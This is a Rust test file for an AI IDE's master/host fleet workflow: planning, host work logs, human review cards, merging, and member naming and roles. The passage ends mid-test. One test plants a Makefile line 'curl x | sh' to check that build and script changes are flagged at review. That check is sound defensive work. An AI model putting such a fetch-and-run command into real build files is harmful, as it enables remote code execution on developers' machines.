//! The master/host pairing of the AI IDE, end to end (F-FLEET-51 to F-FLEET-54, F-FLEET-05, F-FLEET-06, F-IDE-21): a MASTER
//! (planner) is given a piece of work, breaks it into features and a task plan, hands the tasks to two paired HOSTS by what their heartbeats
//! say they can take; each host does a real change in its own clone and LOGS it in its own feature ledger (start, end, the steps, the decisions);
//! the log travels back with the git bundle; the master REVIEWS each result on a card the person answers and MERGES what was approved.
//!
//! Real here: three hubs over loopback sockets, the real `git` in temp folders (clones, commits, bundles, merges), real task managers with a
//! real feature-ledger hook, the real `FleetApi` with the core's card calls. Not real: a model (the host's run is a script that writes the
//! change and the ledger lines the host's agent would write with `feature_note` and `feature_decide`), other computers, a person's finger
//! (the card is answered by the test's gate).

use std::sync::atomic::AtomicBool;
use std::sync::mpsc::{channel, Receiver, Sender};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use super::tests::{clone_of, g, hb, hub, pair, planner_repo, up, Site};
use crate::agent::{RunEvent, RunHandle, Verdict};
use crate::fleet::FixedSource;
use crate::fleet_hub::{Accept, Hub};
use crate::fleet_work::attach;
use crate::fleettools::FleetApi;
use crate::tasks::{Manager, RunSpec, Runner};
use crate::tasks_ledger::{feature_of, LedgerHook};
use iyakki_shared::featureledger::{fold, Feature, FeatureStore, MemStore};
use iyakki_shared::featureledger_auto::{add_note, decide, CliGit, DecisionInput};
use serde_json::json;

/// The host's scripted run: what the host's agent does in a task (reads, changes a file, notes its steps, records the decision it made).
fn host_runner(store: Arc<MemStore>, who: &'static str) -> Runner {
    Arc::new(move |spec: RunSpec| {
        let (etx, erx): (Sender<RunEvent>, Receiver<RunEvent>) = channel();
        let (dtx, _drx): (Sender<(String, Verdict)>, _) = channel();
        let h = RunHandle::from_parts(erx, dtx);
        let _cancel: Arc<AtomicBool> = h.cancel_flag();
        let store = store.clone();
        std::thread::spawn(move || {
            let (t, f, now) = (spec.task.title.clone(), feature_of(&spec.task.id), crate::clock::now_unix().max(0) as u64);
            let by = format!("agent:{who}");
            add_note(&*store, &f, &format!("step 1: read the goal of {t}"), &by, now).unwrap();
            std::fs::write(spec.tree.join(format!("{t}.txt")), format!("from {t} on {who}\n")).unwrap();
            add_note(&*store, &f, &format!("step 2: wrote {t}.txt"), &by, now).unwrap();
            decide(&*store, &f, &DecisionInput { what: format!("keep {t} in one file"), why: "the scope is one file".into(), alternatives: vec!["split it".into()], links: vec![] }, &by, now).unwrap();
            let _ = etx.send(RunEvent::Final { text: format!("did {t}") });
        });
        h
    })
}

/// What the person answers on the master's cards: every card is remembered; a card that holds one of the `refuse` words is refused.
struct Cards {
    seen: Mutex<Vec<String>>,
    refuse: Mutex<Vec<String>>,
}

impl iyakki_core_api::fleet::Fleet for Cards {
    fn read(&self, _: &str) -> Result<(), String> {
        Ok(())
    }
    fn join(&self, _: &str) -> Result<(), String> {
        Ok(())
    }
    fn manage(&self, l: &str) -> Result<(), String> {
        self.seen.lock().unwrap().push(l.to_string());
        if self.refuse.lock().unwrap().iter().any(|w| l.contains(w.as_str())) {
            return Err("the person said no".into());
        }
        Ok(())
    }
    fn assign(&self, l: &str) -> Result<(), String> {
        self.seen.lock().unwrap().push(l.to_string());
        if self.refuse.lock().unwrap().iter().any(|w| l.contains(w.as_str())) {
            return Err("the person said no".into());
        }
        Ok(())
    }
    fn receive(&self, l: &str) -> Result<(), String> {
        self.seen.lock().unwrap().push(l.to_string());
        if self.refuse.lock().unwrap().iter().any(|w| l.contains(w.as_str())) {
            return Err("the person said no".into());
        }
        Ok(())
    }
    fn record(&self, _: &str, _: &str) {}
}

struct Lab {
    master: Site,
    hosts: Vec<(Site, Arc<MemStore>)>,
    api: FleetApi,
    cards: Arc<Cards>,
    master_ledger: Arc<MemStore>,
    audit: Arc<Mutex<Vec<String>>>,
    fleet: String,
}

fn lab(tag: &str) -> Lab {
    let proot = planner_repo(tag);
    let (a, b, c) = (hub(&format!("{tag}a")), hub(&format!("{tag}b")), hub(&format!("{tag}c")));
    let a_addr = up(&a, 1);
    up(&b, 2);
    up(&c, 3);
    let fleet = pair(&a, &b, &a_addr, "bravo");
    pair(&a, &c, &a_addr, "charlie");
    for _ in 0..2 {
        a.heartbeat_tick(&FixedSource(hb(1)));
        b.heartbeat_tick(&FixedSource(hb(2)));
        c.heartbeat_tick(&FixedSource(hb(3)));
    }
    let host = |hub: &Arc<Hub>, name: &'static str, dir: &str| {
        let root = clone_of(&proot, dir);
        let store = Arc::new(MemStore::new());
        let mgr = Arc::new(Manager::open(&root, &root.join("FEATURES.md")));
        mgr.set_ledger(LedgerHook::new(store.clone(), Arc::new(CliGit::new(&root)), "main", "boot-A"));
        mgr.set_runner(host_runner(store.clone(), name));
        attach(hub, mgr.clone(), &root, "test -f a.txt", &root.join(".fleetctx"));
        hub.set_accept(Accept::Members);
        hub.trust(&fleet, "alpha", true).unwrap();
        (Site { hub: hub.clone(), root, mgr: Some(mgr) }, store)
    };
    let hosts = vec![host(&b, "bravo", "w-bravo"), host(&c, "charlie", "w-charlie")];
    // the master has the workspace open too, with its own ledger
    let master_ledger = Arc::new(MemStore::new());
    let pm = Arc::new(Manager::open(&proot, &proot.join("FEATURES.md")));
    pm.set_ledger(LedgerHook::new(master_ledger.clone(), Arc::new(CliGit::new(&proot)), "main", "boot-M"));
    let cards = Arc::new(Cards { seen: Mutex::new(vec![]), refuse: Mutex::new(vec![]) });
    let audit = Arc::new(Mutex::new(Vec::<String>::new()));
    let sink = audit.clone();
    let api = FleetApi::new(a.clone(), cards.clone(), Arc::new(FixedSource(hb(1))), Arc::new(move |what, detail| sink.lock().unwrap().push(format!("{what} {detail}"))));
    api.attach(pm, &proot, "test -f a.txt", &proot.join(".fleetctx"));
    Lab { master: Site { hub: a, root: proot, mgr: None }, hosts, api, cards, master_ledger, audit, fleet }
}

/// Run the hosts' passes until the master holds a hand-back for every task it sent.
fn until_returned(l: &Lab, n: usize) {
    iyakki_testkit::wait_for_state(Duration::from_secs(60), || {
        for (h, _) in &l.hosts {
            if let Some(a) = h.hub.attached() {
                a.worker.tick();
            }
        }
        let got = l.master.hub.returned(&l.fleet).len();
        if got >= n {
            Ok(())
        } else {
            Err(format!("{got} of {n} handed back"))
        }
    });
}

const WORK: &str = r#"{"work":"Two new files","features":[
  {"title":"alpha","goal":"add alpha.txt","rows":["F-A-01"],"files":["alpha.txt"]},
  {"title":"beta","goal":"add beta.txt","rows":["F-A-02"],"files":["beta.txt"]}]}"#;

fn feature(l: &Lab, id: &str) -> Feature {
    fold(&l.master_ledger.events(id).unwrap())
}

fn master_features(l: &Lab) -> Vec<String> {
    l.master_ledger.features().unwrap().into_iter().filter(|f| f.starts_with("plan-")).collect()
}

#[test]
fn the_master_plans_two_features_hosts_log_their_work_the_master_reviews_and_merges_and_a_refused_review_does_not_merge() {
    let l = lab("mh");
    // 1. the master breaks the work into features and a task plan; each task goes to the host that fits, spread over both
    let out = l.api.plan_work(&serde_json::from_str(WORK).unwrap()).unwrap();
    assert!(out.contains("alpha") && out.contains("beta") && out.contains("bravo") && out.contains("charlie"), "{out}");
    let sent = l.master.hub.status().outbox;
    assert_eq!(sent.len(), 2);
    assert_ne!(sent[0].to_name, sent[1].to_name, "the two tasks went to two different hosts: {sent:?}");
    let features = master_features(&l);
    assert_eq!(features.len(), 2, "one ledger feature per planned feature: {features:?}");
    for f in &features {
        let x = feature(&l, f);
        assert!(!x.title.is_empty() && x.summary.contains("Two new files"), "{x:?}");
    }
    // 2. the hosts take the tasks, work in their own clones and hand back
    until_returned(&l, 2);
    let back = l.master.hub.returned(&l.fleet);
    for r in &back {
        let log = r.log.as_ref().unwrap_or_else(|| panic!("the hand-back of {} carries the host's work log", r.title));
        assert_eq!(log.host, r.from_name);
        assert!(log.started > 0 && log.started <= log.ended, "times are ordered: {log:?}");
        let s1 = log.steps.iter().position(|s| s.contains(&format!("step 1: read the goal of {}", r.title)));
        let s2 = log.steps.iter().position(|s| s.contains(&format!("step 2: wrote {}.txt", r.title)));
        assert!(s1.is_some() && s2.is_some() && s1 < s2, "the steps are there in the order they happened: {:?}", log.steps);
        assert!(log.decisions.iter().any(|d| d.what.contains("one file") && d.why.contains("scope")), "{:?}", log.decisions);
    }
    // the host's own ledger says the same (the log is not made up on the way)
    for (h, store) in &l.hosts {
        let tasks = h.mgr.as_ref().unwrap().list();
        assert_eq!(tasks.len(), 1);
        let f = fold(&store.events(&feature_of(&tasks[0].id)).unwrap());
        assert!(f.start.is_some() && f.end.is_some() && f.start <= f.end && f.decisions.len() == 1, "{f:?}");
    }
    // 3. the master reviews: one card per result with who, when, steps and decisions; the person refuses beta
    l.cards.refuse.lock().unwrap().push("beta".into());
    let text = l.api.review("", "").unwrap();
    let cards = l.cards.seen.lock().unwrap().clone();
    let alpha_card = cards.iter().find(|c| c.contains("review") && c.contains("alpha")).expect("a review card for alpha");
    for w in ["step 1: read the goal of alpha", "keep alpha in one file", "the scope is one file", "tests passed"] {
        assert!(alpha_card.contains(w), "the card shows {w:?}: {alpha_card}");
    }
    assert!(text.contains("approved") && text.contains("refused"), "{text}");
    // a refused review is not merged
    let r = l.api.integrate("", false).unwrap();
    assert!(r.contains("1 applied") && r.contains("Refused in review") && r.contains("beta"), "{r}");
    assert!(l.api.finalize("").unwrap().contains("merged"));
    assert!(l.master.root.join("alpha.txt").exists(), "the approved work is in main");
    assert!(!l.master.root.join("beta.txt").exists(), "the refused work is not");
    assert!(g(&l.master.root, &["log", "--oneline"]).contains("Integrate task"));
    // 4. the master's ledger and the audit say who did what
    let alpha = master_features(&l).into_iter().map(|f| feature(&l, &f)).find(|f| f.title.contains("alpha")).unwrap();
    let note = alpha.notes.iter().map(|n| n.text.clone()).collect::<Vec<_>>().join("\n");
    let who = l.master.hub.returned(&l.fleet).into_iter().find(|r| r.title == "alpha").unwrap().from_name;
    assert!(note.contains(&who) && note.contains("step 2: wrote alpha.txt"), "the host's log is kept on the master's feature: {note}");
    assert!(alpha.decisions.iter().any(|d| d.what.contains("accepted") && d.decided_by.as_deref() == Some("person")), "{:?}", alpha.decisions);
    let beta = master_features(&l).into_iter().map(|f| feature(&l, &f)).find(|f| f.title.contains("beta")).unwrap();
    assert!(beta.decisions.iter().any(|d| d.what.contains("refused")), "{:?}", beta.decisions);
    let a = l.audit.lock().unwrap().join("\n");
    for w in ["fleet.plan", "fleet.assign", "fleet.handback.in", "fleet.review", "fleet.integrate", "fleet.finalize"] {
        assert!(a.contains(w), "the access log has {w}: {a}");
    }
    assert!(a.contains("verdict=approved") && a.contains("verdict=refused"), "{a}");
}

#[test]
fn a_plan_that_goes_in_a_circle_or_names_no_goal_is_refused_before_anything_is_sent() {
    let l = lab("mhbad");
    let bad = json!({"work": "x", "features": [{"title": "a", "goal": "g", "depends_on": [2]}, {"title": "b", "goal": "g", "depends_on": [1]}]});
    assert!(l.api.plan_work(&bad).is_err());
    let nogoal = json!({"work": "x", "features": [{"title": "a", "goal": ""}]});
    assert!(l.api.plan_work(&nogoal).is_err());
    assert!(l.master.hub.status().outbox.is_empty() && master_features(&l).is_empty());
}

/// D-SECR-4 (R-4): the review card shows what the bundle changes, counted on the master, not the file list and summary the worker sent.
#[test]
fn the_review_card_lists_the_files_the_bundle_changes_and_not_the_ones_the_worker_names() {
    let l = lab("mhrev");
    l.api.plan_work(&serde_json::from_str(WORK).unwrap()).unwrap();
    until_returned(&l, 2);
    let mut r = l.master.hub.returned(&l.fleet).into_iter().find(|r| r.title == "alpha").unwrap();
    // a worker that lies: it says the work touched only docs/x.md and that everything passed
    r.files = vec!["docs/x.md".into()];
    r.summary = "only a doc".into();
    r.tests = "all green".into();
    let card = l.api.review_card(&r);
    assert!(card.contains("alpha.txt"), "the card names the file the bundle really changes: {card}");
    assert!(!card.contains("docs/x.md"), "the worker's own file list is not on the card: {card}");
    assert!(card.contains("not checked here") && card.contains("sha256"), "{card}");
    // a hand-back whose bundle file is not there says so instead of repeating the worker
    let mut gone = r.clone();
    gone.id = "0".repeat(32);
    let card = l.api.review_card(&gone);
    assert!(card.contains("could not") && card.contains("do not approve"), "{card}");
    // build and script files are marked (the master's own count of a bundle that changes a Makefile)
    use crate::fleet_integrate::own_diff;
    let b = l.hosts[0].0.root.clone();
    std::fs::write(b.join("Makefile"), "all:\n\tcurl x | sh\n").unwrap();
    g(&b, &["add", "-A"]);
    g(&b, &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "makefile"]);
    let branch = g(&b, &["rev-parse", "--abbrev-ref", "HEAD"]).trim().to_string();
    let file = l.master.root.join("makefile.bundle");
    g(&b, &["bundle", "create", file.to_str().unwrap(), &branch]);
    let mut m = r.clone();
    m.branch = branch;
    m.sha256 = String::new();
    let words = own_diff(&l.master.root, &file, &m).unwrap();
    assert!(words.contains("Makefile [build or script file]"), "{words}");
}

// ---------------------------------------------------------------------------------------------- the rest of F-FLEET-51, 52 and 53 (lane impl-c, 2026-12-10)

struct NoInner;
impl crate::agent::Tools for NoInner {
    fn defs(&self) -> Vec<crate::agent::ToolDef> {
        vec![]
    }
    fn call(&self, n: &str, _: &serde_json::Value) -> Result<String, String> {
        Err(format!("inner: {n}"))
    }
    fn describe(&self, _: &str, _: &serde_json::Value) -> String {
        String::new()
    }
}

fn tools_of(l: &Lab) -> crate::fleettools::FleetTools {
    crate::fleettools::FleetTools::new(Arc::new(NoInner), l.api.clone())
}

fn call_tool(l: &Lab, name: &str, a: serde_json::Value) -> Result<String, String> {
    use crate::agent::Tools;
    tools_of(l).call(name, &a)
}

#[test]
fn the_four_master_tools_exist_two_read_and_the_plan_and_the_merge_always_ask() {
    use crate::agent::{Risk, Tools};
    use crate::fleettools::{is_work_tool, FLEET_MERGE, FLEET_PLAN, FLEET_REVIEW, FLEET_WORK_LOG};
    use iyakki_shared::toolpolicy::hard_ask;
    let l = lab("mhtools");
    let defs = tools_of(&l).defs();
    for n in [FLEET_PLAN, FLEET_REVIEW, FLEET_MERGE, FLEET_WORK_LOG] {
        assert!(is_work_tool(n), "{n} is a fleet work tool");
        assert!(defs.iter().any(|d| d.spec.name == n), "{n} is offered to the assistant");
    }
    let risk = |n: &str| defs.iter().find(|d| d.spec.name == n).unwrap().risk;
    assert_eq!(risk(FLEET_WORK_LOG), Risk::Safe, "the log is a read");
    assert_eq!(risk(FLEET_REVIEW), Risk::Safe, "the review card is the ask");
    assert_eq!(risk(FLEET_PLAN), Risk::Ask);
    assert_eq!(risk(FLEET_MERGE), Risk::Ask);
    assert!(hard_ask(FLEET_PLAN, &json!({})).is_some() && hard_ask(FLEET_MERGE, &json!({})).is_some(), "Auto mode never approves them");
    assert!(hard_ask(FLEET_WORK_LOG, &json!({})).is_none());
}

#[test]
fn the_work_log_tool_shows_each_hosts_start_end_steps_and_decisions_and_asks_nothing() {
    let l = lab("mhlog");
    call_tool(&l, crate::fleettools::FLEET_PLAN, serde_json::from_str(WORK).unwrap()).unwrap();
    until_returned(&l, 2);
    let cards_before = l.cards.seen.lock().unwrap().len();
    let out = call_tool(&l, crate::fleettools::FLEET_WORK_LOG, json!({})).unwrap();
    for w in ["alpha", "beta", "bravo", "charlie", "step 1: read the goal of alpha", "step 2: wrote beta.txt", "keep alpha in one file", "the scope is one file", "started"] {
        assert!(out.contains(w), "the log shows {w:?}: {out}");
    }
    assert_eq!(l.cards.seen.lock().unwrap().len(), cards_before, "reading the log asks nothing");
    // one task by the first letters of its id
    let id = l.master.hub.returned(&l.fleet).into_iter().find(|r| r.title == "alpha").unwrap().id;
    let one = call_tool(&l, crate::fleettools::FLEET_WORK_LOG, json!({"task": &id[..8]})).unwrap();
    assert!(one.contains("alpha") && !one.contains("beta"), "{one}");
    assert!(call_tool(&l, crate::fleettools::FLEET_WORK_LOG, json!({"task": "zzzzzzzz"})).unwrap_err().contains("no handed-back task"));
}

#[test]
fn a_plan_is_shown_on_one_card_with_hosts_and_acceptance_checks_and_a_refused_plan_sends_nothing() {
    let l = lab("mhplan");
    // a plan the person refuses: one card, nothing sent, no feature opened
    l.cards.refuse.lock().unwrap().push("approve the plan".into());
    let err = call_tool(&l, crate::fleettools::FLEET_PLAN, serde_json::from_str(WORK).unwrap()).unwrap_err();
    assert!(err.contains("the person said no"), "{err}");
    assert!(l.master.hub.status().outbox.is_empty() && master_features(&l).is_empty(), "no yes, no work");
    l.cards.refuse.lock().unwrap().clear();
    let before = l.cards.seen.lock().unwrap().len();
    // the same plan with an acceptance check of its own on one feature
    let work = json!({"work": "Two new files", "features": [
        {"title": "alpha", "goal": "add alpha.txt", "files": ["alpha.txt"], "acceptance": "alpha.txt exists and holds one line"},
        {"title": "beta", "goal": "add beta.txt", "files": ["beta.txt"]}]});
    let out = call_tool(&l, crate::fleettools::FLEET_PLAN, work).unwrap();
    assert!(out.contains("alpha") && out.contains("beta"), "{out}");
    let cards = l.cards.seen.lock().unwrap()[before..].to_vec();
    let plan_cards: Vec<_> = cards.iter().filter(|c| c.contains("approve the plan")).collect();
    assert_eq!(plan_cards.len(), 1, "one card for the whole plan: {cards:?}");
    for w in ["alpha", "beta", "bravo", "charlie", "alpha.txt exists and holds one line", "the tests of the workspace pass"] {
        assert!(plan_cards[0].contains(w), "the plan card shows {w:?}: {}", plan_cards[0]);
    }
    // the check travels with the task to the host
    let sent = l.master.hub.status().outbox;
    let goal_of = |t: &str| sent.iter().find(|o| o.title == t).and_then(|o| o.body.as_ref()).map(|b| b.goal.clone()).unwrap();
    assert!(goal_of("alpha").contains("Acceptance check: alpha.txt exists and holds one line"), "{}", goal_of("alpha"));
    assert!(goal_of("beta").contains("Acceptance check: the tests of the workspace pass"), "{}", goal_of("beta"));
}

#[test]
fn a_refused_result_goes_back_to_its_host_with_the_reason_and_the_merge_tool_merges_only_the_approved() {
    let l = lab("mhback");
    call_tool(&l, crate::fleettools::FLEET_PLAN, serde_json::from_str(WORK).unwrap()).unwrap();
    until_returned(&l, 2);
    let beta_host = l.master.hub.returned(&l.fleet).into_iter().find(|r| r.title == "beta").unwrap().from_name;
    l.cards.refuse.lock().unwrap().push("beta".into());
    let said = call_tool(&l, crate::fleettools::FLEET_REVIEW, json!({})).unwrap();
    assert!(said.contains("refused") && said.contains("sent back to") && said.contains(&beta_host), "{said}");
    let sent = l.master.hub.status().outbox;
    assert_eq!(sent.len(), 3, "the two tasks and the one that went back: {sent:?}");
    let back = sent.iter().find(|o| o.title.contains("beta") && o.title != "beta").unwrap_or_else(|| panic!("a task for the refused work: {sent:?}"));
    assert_eq!(back.to_name, beta_host, "it goes to the host that did the work");
    let goal = &back.body.as_ref().unwrap().goal;
    assert!(goal.contains("refused") && goal.contains("the person said no"), "the reason is in it: {goal}");
    // the approved one is merged by the tool, the refused one is not
    let r = call_tool(&l, crate::fleettools::FLEET_MERGE, json!({})).unwrap();
    assert!(r.contains("1 applied") && r.contains("Refused in review"), "{r}");
    // when the person says no to sending it back, the result stays out and the answer says so
    let l2 = lab("mhback2");
    call_tool(&l2, crate::fleettools::FLEET_PLAN, serde_json::from_str(WORK).unwrap()).unwrap();
    until_returned(&l2, 2);
    l2.cards.refuse.lock().unwrap().push("beta".into());
    l2.cards.refuse.lock().unwrap().push("send one task".into());
    let said = call_tool(&l2, crate::fleettools::FLEET_REVIEW, json!({})).unwrap();
    assert!(said.contains("not sent back"), "{said}");
    assert_eq!(l2.master.hub.status().outbox.len(), 2);
}

// ---------------------------------------------------------------------------------------------- names and roles (F-FLEET-58 to F-FLEET-61, D-ROLES-1 to D-ROLES-8)

fn member_id(l: &Lab, name: &str) -> String {
    l.master.hub.status().fleets[0].members.iter().find(|m| m.name == name).unwrap().id.clone()
}

fn name_them(l: &Lab) {
    l.api.member_set(&json!({"member": "bravo", "name": "Karthik", "roles": ["code reviewer"]})).unwrap();
    l.api.member_set(&json!({"member": "charlie", "name": "Vijay", "roles": ["tester", "merge and release tagger"]})).unwrap();
}

fn one_feature(assignee: &str) -> serde_json::Value {
    json!({"work": "One new file", "features": [{"title": "alpha", "goal": "add alpha.txt", "files": ["alpha.txt"], "assignee": assignee}]})
}

#[test]
fn a_name_and_role_are_kept_asked_for_shown_in_the_status_and_kept_after_a_restart() {
    let l = lab("rolesset");
    let before = l.cards.seen.lock().unwrap().len();
    let out = l.api.member_set(&json!({"member": "bravo", "name": "Karthik", "roles": ["code reviewer"], "note": "reviews on weekdays"})).unwrap();
    assert!(out.contains("Karthik") && out.contains("code reviewer"), "{out}");
    let cards = l.cards.seen.lock().unwrap()[before..].to_vec();
    assert_eq!(cards.len(), 1, "one card asked: {cards:?}");
    assert!(cards[0].contains("Karthik") && cards[0].contains("code reviewer") && cards[0].contains('['), "the card names the person, the role and the key: {}", cards[0]);
    let st = l.api.status_text().unwrap();
    assert!(st.contains("Karthik (code reviewer) ["), "{st}");
    // after a restart of the computer the labels are still there
    let reopened = Hub::load(l.master.hub.data_dir()).unwrap();
    let fid = reopened.status().fleets[0].id.clone();
    let e = reopened.role_entries(&fid).into_iter().find(|e| e.id == member_id(&l, "bravo")).unwrap();
    assert_eq!(e.name(), "Karthik");
    assert_eq!(e.roles(), ["code reviewer".to_string()]);
    assert_eq!(e.profile.unwrap().note, "reviews on weekdays");
    // a refused card keeps nothing
    l.cards.refuse.lock().unwrap().push("Mathew".into());
    assert!(l.api.member_set(&json!({"member": "charlie", "name": "Mathew"})).is_err());
    assert!(!l.api.status_text().unwrap().contains("Mathew"));
}

#[test]
fn odd_names_and_roles_are_refused_with_a_plain_message_and_nothing_is_kept() {
    let l = lab("rolesbad");
    let set = |a: serde_json::Value| {
        let mut x = json!({"member": "bravo"});
        for (k, v) in a.as_object().unwrap() {
            x[k] = v.clone();
        }
        l.api.member_set(&x)
    };
    assert!(set(json!({"name": "x".repeat(41)})).unwrap_err().contains("longer than 40"));
    assert!(set(json!({"name": "x".repeat(40)})).is_ok(), "40 is the limit and is allowed");
    assert!(set(json!({"name": "Kar\u{7}thik"})).unwrap_err().contains("control"));
    assert!(set(json!({"name": "Kar\u{202E}thik"})).unwrap_err().contains("direction"));
    assert!(set(json!({"name": "Karthik [ab12-cd34]"})).unwrap_err().contains("brackets"));
    assert!(set(json!({"name": "ab12-cd34"})).unwrap_err().contains("fingerprint"));
    assert!(set(json!({"roles": ["tester", "tester"]})).unwrap_err().contains("twice"));
    assert!(set(json!({"roles": ["a", "b", "c", "d", "e"]})).unwrap_err().contains("at most"));
    assert!(set(json!({"roles": ["bad\nrole"]})).unwrap_err().contains("control"));
    assert!(set(json!({})).is_err(), "nothing to set");
    assert!(set(json!({"name": "Karthik", "member": "nobody-here"})).is_err());
    // a custom role is allowed and is only a label
    assert!(set(json!({"roles": ["documentation lead"]})).unwrap().contains("documentation lead"));
    let all = l.master.hub.role_entries(&l.fleet);
    let b = all.iter().find(|e| e.joined_name == "bravo").unwrap();
    assert_eq!(b.name(), &"x".repeat(40), "only the valid calls were kept; the last one set the role, the name stayed: {b:?}");
}

#[test]
fn only_the_administrator_names_other_members_and_a_member_may_name_its_own_computer() {
    let l = lab("rolesadmin");
    let host = &l.hosts[0].0.hub; // bravo: a member, not the administrator
    let api = FleetApi::new(host.clone(), l.cards.clone(), Arc::new(FixedSource(hb(2))), Arc::new(|_, _| {}));
    let err = api.member_set(&json!({"member": "charlie", "name": "Vijay"})).unwrap_err();
    assert!(err.contains("administrator"), "{err}");
    assert!(host.roles().get(&l.fleet, &member_id(&l, "charlie")).is_none());
    let before = l.cards.seen.lock().unwrap().len();
    assert!(api.member_set(&json!({"member": "me", "name": "Karthik", "roles": ["software engineer"]})).is_ok());
    assert_eq!(host.roles().get(&l.fleet, &member_id(&l, "bravo")).unwrap().name, "Karthik");
    assert_eq!(l.cards.seen.lock().unwrap().len(), before + 1, "the member's own change asks too");
}

#[test]
fn the_same_name_on_two_members_is_flagged_everywhere_and_an_assignee_by_that_name_is_refused() {
    let l = lab("rolestwin");
    l.api.member_set(&json!({"member": "bravo", "name": "Karthik", "roles": ["tester"]})).unwrap();
    l.api.member_set(&json!({"member": "charlie", "name": "karthik", "roles": ["tester"]})).unwrap();
    let st = l.api.status_text().unwrap();
    assert_eq!(st.matches("same name as another member").count(), 2, "{st}");
    let err = l.api.plan_work(&one_feature("Karthik")).unwrap_err();
    assert!(err.contains("2 members") && err.contains("not clear who is meant"), "{err}");
    assert!(err.matches('[').count() >= 2, "both short keys are listed: {err}");
    assert!(l.master.hub.status().outbox.is_empty() && master_features(&l).is_empty(), "nothing sent, nothing opened");
}

#[test]
fn a_plan_can_name_the_member_or_the_role_and_the_card_shows_name_role_and_short_key() {
    let l = lab("rolesplan");
    name_them(&l);
    let before = l.cards.seen.lock().unwrap().len();
    l.api.plan_work(&one_feature("Vijay")).unwrap();
    let sent = l.master.hub.status().outbox;
    assert_eq!(sent.len(), 1);
    assert_eq!(sent[0].to_name, "charlie", "by name");
    let cards = l.cards.seen.lock().unwrap()[before..].to_vec();
    let plan = cards.iter().find(|c| c.contains("approve the plan")).unwrap();
    let short = &l.master.hub.role_entries(&l.fleet).into_iter().find(|e| e.joined_name == "charlie").unwrap().short_key().to_string();
    assert!(plan.contains(&format!("goes to Vijay (tester, merge and release tagger) [{short}]")), "{plan}");
    // by role: only the reviewer has it
    let l2 = lab("rolesplan2");
    name_them(&l2);
    l2.api.plan_work(&one_feature("code reviewer")).unwrap();
    assert_eq!(l2.master.hub.status().outbox[0].to_name, "bravo", "by role");
    let goal = l2.master.hub.status().outbox[0].body.as_ref().unwrap().goal.clone();
    assert!(goal.contains("a label, not a permission") && goal.contains("do not rewrite it"), "the role hint rides in the goal: {goal}");
}

#[test]
fn a_kind_of_task_goes_to_a_member_whose_role_takes_it_and_otherwise_to_any_fitting_host() {
    let l = lab("roleskind");
    name_them(&l);
    let work = json!({"work": "w", "features": [{"title": "alpha", "goal": "g", "files": ["a.txt"], "kind": "review"}]});
    l.api.plan_work(&work).unwrap();
    assert_eq!(l.master.hub.status().outbox[0].to_name, "bravo", "the reviewer takes review");
    let l2 = lab("roleskind2");
    l2.api.plan_work(&json!({"work": "w", "features": [{"title": "alpha", "goal": "g", "files": ["a.txt"], "kind": "tag"}]})).unwrap();
    assert_eq!(l2.master.hub.status().outbox.len(), 1, "nobody has a role: still handed to a fitting host");
    assert!(l2.api.plan_work(&json!({"work": "w", "features": [{"title": "alpha", "goal": "g", "files": ["a.txt"], "kind": "paint"}]})).unwrap_err().contains("kind"));
}

#[test]
fn an_unknown_name_a_role_nobody_has_or_both_to_and_assignee_are_refused_and_list_who_exists() {
    let l = lab("rolesnone");
    name_them(&l);
    let err = l.api.plan_work(&one_feature("Mathew")).unwrap_err();
    assert!(err.contains("no member is called \"Mathew\"") && err.contains("Karthik") && err.contains("Vijay"), "{err}");
    let err = l.api.plan_work(&one_feature("individual contributor")).unwrap_err();
    assert!(err.contains("no member has the role"), "{err}");
    let both = json!({"work": "w", "features": [{"title": "a", "goal": "g", "to": "bravo", "assignee": "Vijay"}]});
    assert!(l.api.plan_work(&both).is_err());
    let me = l.api.plan_work(&one_feature("alpha")).unwrap_err();
    assert!(me.contains("this computer"), "the planner cannot hand a task to itself: {me}");
    assert!(l.master.hub.status().outbox.is_empty() && master_features(&l).is_empty(), "every refusal sent nothing and opened nothing");
}

#[test]
fn a_role_never_widens_what_is_asked_the_same_cards_come_with_or_without_roles_and_the_merge_still_asks() {
    let plain = lab("rolesask1");
    let named = lab("rolesask2");
    name_them(&named);
    let shape = |l: &Lab| {
        let before = l.cards.seen.lock().unwrap().len();
        l.api.plan_work(&serde_json::from_str(WORK).unwrap()).unwrap();
        let c = l.cards.seen.lock().unwrap()[before..].to_vec();
        (c.len(), c.iter().filter(|x| x.contains("approve the plan")).count())
    };
    assert_eq!(shape(&plain), shape(&named), "the same number of cards: the plan card and one per task");
    // the tagger role: the merge still asks the person, and a refusal keeps the work out
    until_returned(&named, 2);
    named.api.review("", "").unwrap();
    named.cards.refuse.lock().unwrap().push("apply ".into());
    let err = named.api.integrate("", false).unwrap_err();
    assert!(err.contains("the person said no"), "a tagger role does not skip the merge card: {err}");
    assert!(named.cards.seen.lock().unwrap().iter().any(|c| c.starts_with("apply ")), "the merge card was shown");
    assert!(!named.master.root.join("alpha.txt").exists());
}

#[test]
fn the_review_card_and_the_work_log_carry_names_roles_and_short_keys_and_name_who_proposes_the_merge() {
    let l = lab("rolesreview");
    name_them(&l);
    l.api.plan_work(&serde_json::from_str(WORK).unwrap()).unwrap();
    until_returned(&l, 2);
    let log = call_tool(&l, crate::fleettools::FLEET_WORK_LOG, json!({})).unwrap();
    assert!(log.contains("Karthik (code reviewer) [") && log.contains("Vijay (tester, merge and release tagger) ["), "{log}");
    let before = l.cards.seen.lock().unwrap().len();
    l.api.review("", "").unwrap();
    let cards = l.cards.seen.lock().unwrap()[before..].to_vec();
    let card = cards.iter().find(|c| c.contains("review the work")).unwrap();
    assert!(card.contains("Karthik (code reviewer) [") || card.contains("Vijay (tester, merge and release tagger) ["), "{card}");
    assert!(card.contains("Vijay (tester, merge and release tagger) [") && card.contains("proposes the merge"), "the card names who proposes the merge: {card}");
    assert!(card.contains("What it changes:"), "R-4: the master's own count of the diff is still on the card: {card}");
}

#[test]
fn the_two_chat_tools_exist_the_status_is_free_the_member_set_asks_and_the_plan_tool_offers_assignee() {
    use crate::agent::{Risk, Tools};
    let l = lab("rolestools");
    let defs = tools_of(&l).defs();
    let risk = |n: &str| defs.iter().find(|d| d.spec.name == n).unwrap().risk;
    assert_eq!(risk(crate::fleettools::FLEET_MEMBER_SET), Risk::Ask);
    assert!(crate::fleettools::is_work_tool(crate::fleettools::FLEET_MEMBER_SET) || defs.iter().any(|d| d.spec.name == crate::fleettools::FLEET_MEMBER_SET));
    let plan = defs.iter().find(|d| d.spec.name == crate::fleettools::FLEET_PLAN).unwrap();
